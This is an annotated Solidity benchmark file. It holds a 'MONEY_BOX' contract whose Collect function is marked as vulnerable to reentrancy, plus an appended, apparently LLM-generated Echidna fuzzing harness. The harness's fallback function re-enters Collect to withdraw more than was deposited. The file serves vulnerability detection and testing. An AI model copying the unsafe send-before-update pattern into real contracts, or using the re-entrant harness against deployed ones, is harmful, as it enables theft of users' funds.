/*
 * @source: etherscan.io 
 * @author: -
 * @vulnerable_at_lines: 63
 */

pragma solidity ^0.4.19;

contract MONEY_BOX   
{
    struct Holder   
    {
        uint unlockTime;
        uint balance;
    }
    
    mapping (address => Holder) public Acc;
    
    uint public MinSum;
    
    Log LogFile;
    
    bool intitalized;
    
    function SetMinSum(uint _val)
    public
    {
        if(intitalized)throw;
        MinSum = _val;
    }
    
    function SetLogFile(address _log)
    public
    {
        if(intitalized)throw;
        LogFile = Log(_log);
    }
    
    function Initialized()
    public
    {
        intitalized = true;
    }
    
    function Put(uint _lockTime)
    public
    payable
    {
        var acc = Acc[msg.sender];
        acc.balance += msg.value;
        if(now+_lockTime>acc.unlockTime)acc.unlockTime=now+_lockTime;
        LogFile.AddMessage(msg.sender,msg.value,"Put");
    }
    
    function Collect(uint _am)
    public
    payable
    {
        var acc = Acc[msg.sender];
        if( acc.balance>=MinSum && acc.balance>=_am && now>acc.unlockTime)
        {
            // <yes> <report> REENTRANCY
            if(msg.sender.call.value(_am)())
            {
                acc.balance-=_am;
                LogFile.AddMessage(msg.sender,_am,"Collect");
            }
        }
    }
    
    function() 
    public 
    payable
    {
        Put(0);
    }
    
}


contract Log 
{
    struct Message
    {
        address Sender;
        string  Data;
        uint Val;
        uint  Time;
    }
    
    Message[] public History;
    
    Message LastMsg;
    
    function AddMessage(address _adr,uint _val,string _data)
    public
    {
        LastMsg.Sender = _adr;
        LastMsg.Time = now;
        LastMsg.Val = _val;
        LastMsg.Data = _data;
        History.push(LastMsg);
    }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
pragma solidity ^0.4.19;

contract EchidnaHarness {
    MONEY_BOX public moneyBox;
    uint256 public deposited;
    uint256 public withdrawn;

    function EchidnaHarness() public payable {
        moneyBox = new MONEY_BOX();
        Log log = new Log();
        moneyBox.SetLogFile(address(log));
        moneyBox.SetMinSum(1 ether);
        moneyBox.Initialized();
        moneyBox.Put.value(1 ether)(0);  // attacker deposits 1 ETH
        deposited = 1 ether;
    }

    function attack() public {
        moneyBox.Collect(1 ether);
        // an honest depositor can never withdraw more than it deposited
        assert(withdrawn <= deposited);   // assertion fails => reentrancy CONFIRMED
    }

    function() public payable {
        withdrawn += msg.value;
        if (address(moneyBox).balance >= 1 ether) {
            moneyBox.Collect(1 ether); // re-enter before balance is decremented
        }
    }
}
